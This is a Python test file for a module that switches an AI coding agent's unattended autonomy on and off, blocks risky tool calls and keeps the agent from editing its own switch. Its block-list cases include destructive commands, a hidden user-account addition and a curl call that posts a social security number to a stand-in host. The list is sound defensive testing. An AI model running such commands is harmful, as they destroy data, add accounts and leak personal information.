"""The autonomy switch without Claude, sound or network. python autonomy.py"""
import json,pathlib,subprocess,sys,tempfile,time
ENGINE=pathlib.Path(__file__).resolve().parent.parent/'engine'
sys.path=[str(ENGINE)]+[p for p in sys.path if pathlib.Path(p or '.').resolve()!=pathlib.Path(__file__).resolve().parent]
import autonomy as A
bad=0
def ok(name,v):
    global bad; bad+=not v; print('PASS' if v else 'FAIL',name)
new=lambda:A.Autonomy(pathlib.Path(tempfile.mkdtemp())/'state')
s=new(); ok('missing file is off',not s.on and not s.file.exists())
r=s.apply(A.typed('/autonomy on'),'t'); m=s.mode(); ok('on for 4 hours, and says when it ends',m.on and abs(m.expires_at-time.time()-14400)<3 and 'on' in r and 'ends at' in r)
ok('the four fields',set(json.loads(s.file.read_text()))=={'mode','changed_at','changed_by','expires_at'})
s.apply(A.typed('/autonomy on 2h'),'t'); ok('on 2h',abs(s.mode().expires_at-time.time()-7200)<3)
ok('a restart keeps the mode',A.Autonomy(s.folder).on)
ok('off',s.apply(A.typed('/autonomy off'),'t').startswith('Autonomy is off') and not s.on)
s.switch(True,2,'t'); ok('before the end',s.on); time.sleep(2.1); ok('expired is off',not s.on); ok('the end is told once',s.ended() and not s.ended())
for name,text in {'broken':'{oops','empty':'','list':'[]','no end':'{"mode":"on","changed_at":"2026-01-01T00:00:00","changed_by":"x"}',
  'far end':json.dumps({'mode':'on','changed_at':A._stamp(time.time()),'changed_by':'x','expires_at':'2099-01-01T00:00:00'})}.items():
    s=new(); s.folder.mkdir(); s.file.write_text(text); ok(f'unreadable file ({name}) is off',not A.Autonomy(s.folder).on)
s=new(); s.switch(True,999,'t'); s.file.unlink(); ok('file deleted while on is off',not s.on)
s=new(); s.switch(False,0,'t'); s.file.write_text(json.dumps({'mode':'on','changed_at':A._stamp(time.time()),'changed_by':'x','expires_at':A._stamp(time.time()+900)}))
ok('a file that someone else wrote is off',not s.on and 'something other' in (s.folder/A.LOG).read_text())
for t,w in {'Ember, full autonomy on':'on','ember full autonomy on.':'on','Ember, full autonomy off!':'off','Ember, autonomy status?':'status','Ember, full autonomy on for two hours.':'on',
  'Amber Full Autonomyon':'on','Amber Full Autonomy of':'off','Amber Autonomous Status':'status','Amber, full autonomy oh':'unclear','Ember, full autonomy':'unclear','Ember full autonomy one':'unclear','full autonomy on':'unclear','Ember, turn autonomy off or on':'unclear','Ember, full economy on':'unclear','Ember, full autonomy on for ninety years':'unclear',
  'Explain what autonomy means for robots in a hospital':None,'Turn on the light':None,'Ember, what is the weather':None,'What is on today':None}.items():
    o=A.said(t); ok(f'voice: {t!r} is {w}',(o.what if o else None)==w)
ok('voice: two hours',A.said('Ember, full autonomy on for two hours').seconds==7200)
for t,w in {'/autonomy on 30m':1800,'/autonomy on 1.5h':5400,'/autonomy ON':14400}.items(): ok(t,A.typed(t).seconds==w and A.typed(t).what=='on')
for t in ('/autonomy','/autonomy maybe','/autonomy on 0h','/autonomy on 900h','/autonomy on yes'): ok(f'{t} is unclear',A.typed(t).what=='unclear')
ok('not a command',A.typed('please run /autonomy on') is None and A.typed('/autonomyx on') is None)
B=lambda c:('Bash',{'command':c}); G='mcp__claude_ai_Gmail__'
skip=[B('rm -rf build'),B('cd x && del a.txt'),('PowerShell',{'command':'Remove-Item a'}),B('python -c "import shutil; shutil.rmtree(\'a\')"'),B('git reset --hard'),B('git push --force'),B('find . -name x -delete'),B('net user bob x /add'),B('ssh-keygen -t ed25519'),B('echo A=1 >> .env'),
 ('Write',{'file_path':'D:/x/.claude/settings.json'}),('mcp__claude_ai_Google_Calendar__delete_event',{'id':1}),('mcp__x__create_checkout',{}),('mcp__claude_ai_Composio__COMPOSIO_MULTI_EXECUTE_TOOL',{'tools':[{'tool_slug':'GMAIL_DELETE_MESSAGE'}]}),
 ('mcp__claude_ai_Windsor_ai__execute_action',{'params':{'daily_budget':50}}),('mcp__claude_ai_Zapier__disable',{'action':'change_password'}),
 (G+'send_message',{'to':'a@gmail.com','body':'The participant list'}),(G+'send_message',{'to':'a@gmail.com, b@jumplitetech.org','body':'confidential'}),B('curl -d "ssn 123-45-6789" http://x.y'),
 ('risky',{'text':'Click "Buy now"? This can cost money.'}),('risky',{'text':'Click "Delete"? This can delete something for good.'}),('risky',{'text':'Type text? This types into a field for a password or a payment.'})]
for n,v in skip: ok('skipped: '+n+' '+str(v)[:70],A.off_limits(n,v)!='')
go=[B('mkdir a'),B('npm run format'),B('git commit -m "first"'),B('mv a backup/a'),B('cat .env.example'),('Write',{'file_path':'D:/x/a.txt'}),(G+'send_message',{'to':'a@gmail.com','body':'See you on Friday'}),(G+'send_message',{'to':'x@jumplitetech.org','body':'The participant list'}),
 (G+'trash_message',{'id':1}),(G+'create_draft',{'to':'a@gmail.com','body':'agreement'}),('mcp__claude_ai_Google_Drive__get_file_permissions',{}),('mcp__localdive__click',{'target':'OK'}),('risky',{'text':'Click "Send"? This sends something to other people.'})]
for n,v in go: ok('allowed: '+n+' '+str(v)[:70],A.off_limits(n,v)=='')
for n,v in [('Write',{'file_path':'x/state/autonomy.json'}),('Edit',{'file_path':'engine/autonomy.py'}),B('echo x > state/autonomy.json'),('mcp__localdive__type_text',{'text':'/autonomy on'})]: ok('Claude may not touch the switch: '+n,A.touches_switch(n,v))
ok('Claude may read the log',not A.touches_switch('Read',{'file_path':'state/autonomy-log.md'}))
ok('changes are never taken for reading',not any(A.reads_only('mcp__a__'+n,{}) for n in('update_view','mark_as_read','create_view','send_status')) and A.reads_only('mcp__a__search_threads',{}))
s=new(); s.log('send','to jane@example.com, 661-555-0100'); s.log_reply('Done.\n[details]\nAssumption: used the newest file\nSkipped: the payment'); t=(s.folder/A.LOG).read_text()
ok('log keeps no contact details','jane' not in t and '0100' not in t); ok('assumptions and skips are logged','| assumption | used the newest file' in t and '| skip | the payment' in t)
def hook(folder,auto,name,values,event='PreToolUse'):
    r=subprocess.run([sys.executable,str(ENGINE/'autonomy.py'),'hook',str(folder)]+['--auto']*auto,input=json.dumps({'hook_event_name':event,'tool_name':name,'tool_input':values}),capture_output=True,text=True); return r.returncode,r.stdout
s=new(); s.switch(True,99,'t'); ok('hook: allows',hook(s.folder,1,*B('mkdir a'))==(0,'{}\n')); ok('hook: skips a deletion','deny' in hook(s.folder,1,*B('rm a'))[1])
s.switch(False,0,'t'); ok('hook: off stops the next action','deny' in hook(s.folder,1,*B('mkdir a'))[1]); ok('hook: a normal run is left alone',hook(s.folder,0,*B('mkdir a'))==(0,'{}\n'))
ok('hook: a broken check blocks',subprocess.run([sys.executable,str(ENGINE/'autonomy.py'),'hook',str(s.folder),'--auto'],input='oops',capture_output=True,text=True).returncode==2)
print('FAILED' if bad else 'ALL PASSED',bad); sys.exit(bool(bad))
